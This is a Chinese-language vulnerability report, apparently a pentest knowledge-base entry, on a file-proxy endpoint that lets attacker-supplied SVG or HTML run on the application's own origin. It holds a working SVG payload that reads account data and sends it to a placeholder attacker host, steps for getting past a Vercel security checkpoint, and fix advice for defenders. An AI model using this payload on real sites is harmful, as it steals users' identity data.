# /api/proxy/file 上游响应原样透传 → 同源内容注入（应用源下执行脚本 + 同源读取会话身份数据）

## 一句话结论

`GET /api/proxy/file?url=<urlencoded https>` 把上游响应的 **content-type 与 body 原样回传**，同时**丢掉上游的 Content-Disposition 与全部安全响应头**（CSP / X-Content-Type-Options / X-Frame-Options 计数为 0）。任意登录用户只要让受害者浏览器**顶层导航**打开 `?url=<自己可控的 SVG/HTML>`，脚本就在**应用自身源**（本例 static.<主域>）下执行；
同源后 `fetch(..., {credentials:'include'})` 会自动携带 HttpOnly 会话 Cookie，不需读 `document.cookie` 即可取走本人 email / userId / isAdmin / credits。

上游 URL **不限于站点自有桶**：任意公网 https 主机都放行并原样透传 content-type（实测 `httpbingo.org/html` → `text/html; charset=utf-8` 3742B，`example.com` → `text/html` 577B）。因此验证者用自己的 https 托管即可，无需在目标站注册上传。

## 指纹 / 定位

- 匿名 `GET /api/proxy/file` → `401` / 12B `Unauthorized`（不是 404 catch-all，handler 真实存在，第一层是会话校验）。
- 错误文案族：`Missing url parameter` / `Invalid url` / `Only https allowed` / `Host not allowed`（16B，400）/ `Failed to fetch file: <statusText>`。
- 成功响应带边缘缓存头 `x-vercel-cache: MISS`，与同一 deployment 的其它 `/api/*` 一致。
- 同一 handler 的另一个缺陷面（重定向跟随 → SSRF）见知识库条目 `gptvip-proxy-file-firsthop-whitelist-redirect-follow-ssrf`；上传侧细节见 `gptvip-storage-upload-image-auth-svg-active-content-r2`。

## 前置条件

1. 一个已邮箱验证的**普通**用户会话（`isAdmin:false` 足够；站点开放自注册）。Cookie 名 `__Secure-better-auth.session_token`，**必须带 `.签名` 后缀整串**。
2. 一个可控的 https 资源：目标站 `POST /api/storage/upload-image` 回吐的 R2 公网 URL，或任意公网 https 主机（自建 VPS / httpbingo.org/html）。
3. 受害者已登录（任意普通用户）且**主动打开**构造链接 —— 顶层导航，不是被动 iframe。
4. 全程直连：`curl --noproxy '*'`、浏览器 `--proxy-server=direct://`。平台代理对该类目标常 TLS 握手失败，走代理得 000 / 假阴性。
5. 主域 `/api/*` 若被 Vercel Security Checkpoint 拦（403 + `x-vercel-mitigated: challenge`），改用同 deployment 的 `static.<主域>` 别名域。

## 复现步骤

### 0) 基线（先证明 handler 真实存在、需会话、代理功能可用）

```bash
T=https://static.<主域>
S='__Secure-better-auth.session_token=<REDACTED>'

curl -sS -k --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' "$T/api/proxy/file"
# 期望 401 12   → handler 存在，第一层是会话校验

curl -sS -k --noproxy '*' -H "Cookie: $S" -o /dev/null -w '%{http_code} %{size_download}\n' \
  "$T/api/proxy/file?url=https%3A%2F%2Fexample.com%2F"
# 期望 200 577  → 代理功能正常，普通用户即可用
```

### 1) 备 payload（两种来源，任选其一）

a. 站点自有桶（需登录）：

```
POST /api/storage/upload-image HTTP/2
Host: static.<主域>
Cookie: __Secure-better-auth.session_token=<自身会话>
Content-Type: multipart/form-data; boundary=----X

------X
Content-Disposition: form-data; name="files"; filename="poc.svg"
Content-Type: image/svg+xml

<svg xmlns="http://www.w3.org/2000/svg"><script>
fetch('/api/user/get-user-info',{method:'POST',headers:{'Content-Type':'application/json'},body:'{}',credentials:'include'})
  .then(r=>r.text()).then(t=>{location.href='https://<attacker>/c?d='+encodeURIComponent(t)})
</script></svg>
------X--
```

期望 `200 {"code":0,...,"urls":["https://pub-<bucket>.r2.dev/uploads/<md5>.svg"]}`，该 URL 匿名可读。

b. 任意公网 https 主机（无需注册上传）：

```bash
curl -sS -k --noproxy '*' -H "Cookie: $S" -D - -o /dev/null \
  "$T/api/proxy/file?url=https%3A%2F%2Fhttpbingo.org%2Fhtml"
# 200 / 3742B / content-type: text/html; charset=utf-8
```

### 2) 响应头取证（curl，主判据之一）

```bash
curl -sSk --noproxy '*' -H "Cookie: $S" -D h.txt -o body.svg \
  "$T/api/proxy/file?url=https%3A%2F%2Fpub-<bucket>.r2.dev%2Fuploads%2F<md5>.svg"

grep -iE 'content-type|cache-control|x-vercel-cache|age' h.txt
grep -icE 'content-security-policy|x-content-type-options|content-disposition|x-frame-options' h.txt   # 期望 0
```

期望：`HTTP/2 200`、`content-type: image/svg+xml`、正文 = SVG 原文（实测 SIZE≈1262）、`cache-control: public, max-age=0, must-revalidate`、`x-vercel-cache: MISS`、安全头计数 **0**。

**对照（判据的关键一半）**：直连 `https://pub-<bucket>.r2.dev/uploads/<md5>.svg` 时上游带 `Content-Disposition: inline`；经代理后该头被丢弃，只剩 content-type —— 证明"透传内容却不带保护头"。

### 3) 浏览器层（决定性：证明脚本跑在应用源，而不是上游源）

需要真实浏览器（headless 即可），**直连**：

- `chromedriver --port=9515`；Chromium `--headless=new --no-sandbox --proxy-server=direct:// --ignore-certificate-errors`
- 在同一 browser context 内先注入会话 Cookie（CDP `Network.setCookie`：domain=`static.<主域>`、secure=true、httpOnly=true、value 为完整 `.签名` 串），再 `Page.navigate` 到 proxy URL
- 顶层导航完成后页面内回读：`location.origin` / `document.domain` / `document.contentType` / `document.title`

实测回读：

```json
{"origin":"https://static.<主域>","domain":"static.<主域>","ct":"image/svg+xml","title":"probe"}
```

→ 脚本确实运行在**应用源**下（不是上游 R2 源），同源内容注入成立。

### 4) 同源能力（同页面内 fetch，Cookie 自动携带）

```js
// 页面内执行，credentials:'include'
POST /api/user/get-user-info
Host: static.<主域>
Content-Type: application/json

{}
```

期望 `200 {"code":0,"data":{"name":"...","email":"<受害者邮箱>","emailVerified":true,"ip":"<ip>","id":"<userId>","isAdmin":false,"credits":{"remainingCredits":0}}}`。

可同源读取的其它面（实测均 200）：`POST /api/user/get-user-credits`、`POST /api/order/lookup {"type":"contact","query":"<本人邮箱>"}`（返回本人真实订单号）。`/api/config/get-configs` 本身匿名可读，不算增量。

**要点**：HttpOnly 使 `document.cookie` 读不到 token，但 `fetch` 会自动带上，验证者无需读 token。

### 5) 数据外带

```js
location.href = 'https://<attacker>/c?d=' + encodeURIComponent(fetch 结果);
```

期望监听端收到完整 JSON，含 `origin` + `email` + `userId` + `isAdmin` + `credits`。
注意 `<img src=...>` 图片信标会被混合内容策略拦，**顶层导航通道可用**。

### 6) 同源写接口的 Origin 白名单天然满足

```js
POST /api/articles/fs-<hash>/views
Host: static.<主域>
Origin: https://static.<主域>     // 浏览器自动附加，正是白名单值
Content-Type: application/json

{}
```

期望 `200 {"views":N}` —— 页面内脚本可直接通过 CSRF 语义校验调用写接口。

## 判据（四条同时成立才算闭环）

1. 上游资源匿名可读（200），或公网 https 主机可回吐 text/html。
2. 代理响应 200，`content-type` = 上游声明值，正文逐字节一致，且 `grep -icE 'content-security-policy|x-content-type-options|content-disposition|x-frame-options'` = 0。
3. 浏览器回读 `location.origin` / `document.domain` = **应用源**，`document.contentType` = 注入类型，`document.title` 被脚本改写。
4. 同源 `fetch` 拿回本人真实身份 JSON，且外带通道实收。

## 证伪对照（排除误报，必做）

- 同一个含脚本 SVG **直接用 R2 URL 打开**：`origin = pub-<bucket>.r2.dev`，同段 fetch 打该源 `/api/user/get-user-info` → **401**（无会话/非本站源）。
  → 证明"源"是决定因素，注入点就是 `/api/proxy/file` 的响应透传，而不是 SVG 本身或 R2。
- 匿名访问 `/api/proxy/file?url=...` → **401 / 12B**，故受害者必须是已登录用户（任意普通用户即可），不是零凭据。
- 跨站 iframe 场景（验证者页 `<iframe src=proxy URL>`）：等待 5+6 秒 beacon 零外带，SameSite=Lax 不带会话 Cookie。
  → 该面**需要受害者主动打开链接（顶层导航）**，不是被动嵌入即触发，定级与描述不得夸大。

## 伤害边界（不要越界升级）

- 同源请求 `/Admin/card-keys`（fetch `redirect:'follow'`）→ 落到 `/no-permission`，200 为无权限页，普通用户拿不到后台数据槽位。
- 同源 Next-Action `revealPaymentCardKeyAction(<id>)` 打 `/Settings/payments` → 200 / body `{}`（action 执行但空返回）；`revealCardKeySecretAction(<id>)` 打 `/Admin/card-keys` → 404 `Server action not found.`（页面级绑定，守卫在位）。
- 缓存：该路径恒 `x-vercel-cache: MISS` / `age=0`（匿名 401、带会话 200 均 MISS），且匿名恒 401，**不存在"匿名读缓存拿他人响应"的通道**。
- 未取得管理员会话、后台数据或数据库凭据；本条无管理员交互面。

## 常见失败原因

| 现象 | 原因 |
|---|---|
| `000` / TLS 握手失败 | 没加 `--noproxy '*'`，走了平台代理（浏览器同理需 `--proxy-server=direct://`） |
| 401 / 12B `Unauthorized` | 无 Cookie 或会话过期；需先自注册并完成邮箱验证 |
| 400 `Host not allowed` | 首跳用了 IP 字面量或单标签主机（这是预期的另一缺陷面，不是本条失败） |
| 400 `Only https allowed` / `Invalid url` | `url=` 未完整百分号编码或首跳非 https |
| 代理回 200 但浏览器里不执行脚本 | 用了 iframe 被动嵌入（SameSite=Lax 不带 cookie，且部分浏览器对 sandbox iframe 限制脚本）；必须**顶层导航** |
| 页面执行了但拿不到数据 | 上游 content-type 不是 `image/svg+xml`/`text/html`（浏览器不按脚本解析），或 cookie 注入时漏了 `.签名` 后缀 / domain 写错 |
| 外带没收到 | 用了 `<img>` 信标（混合内容策略会拦），改用 `location.href` 顶层导航 |
| 主域 403 + `x-vercel-mitigated: challenge` | 命中 Vercel Security Checkpoint，换 `static.<主域>` 别名域 |

## 修复要点（给防守方）

1. 代理**不要透传上游 content-type**：统一强制 `Content-Type: application/octet-stream` + `Content-Disposition: attachment` + `X-Content-Type-Options: nosniff`。
2. 用户内容放到**独立 registrable domain**（无会话 Cookie 的沙箱源）上提供，而不是主应用/别名域。
3. 出站目标收紧到站点自有存储域名白名单（当前任意公网 https 均放行）。
4. 若必须内联展示图片，仅允许 `image/png|jpeg|webp|gif`，并对响应加 `Content-Security-Policy: sandbox`（或 `default-src 'none'`）。

## 取证说明

平台流量代理对该目标 TLS 不通，全程 `curl --noproxy '*'` 与 `chromedriver --proxy-server=direct://` 直连，请求未进 traffic 记录器（traffic_refs 为空）。证据以命令回显 + 响应头原文 + 浏览器回读 JSON + 监听端 beacon 日志为准。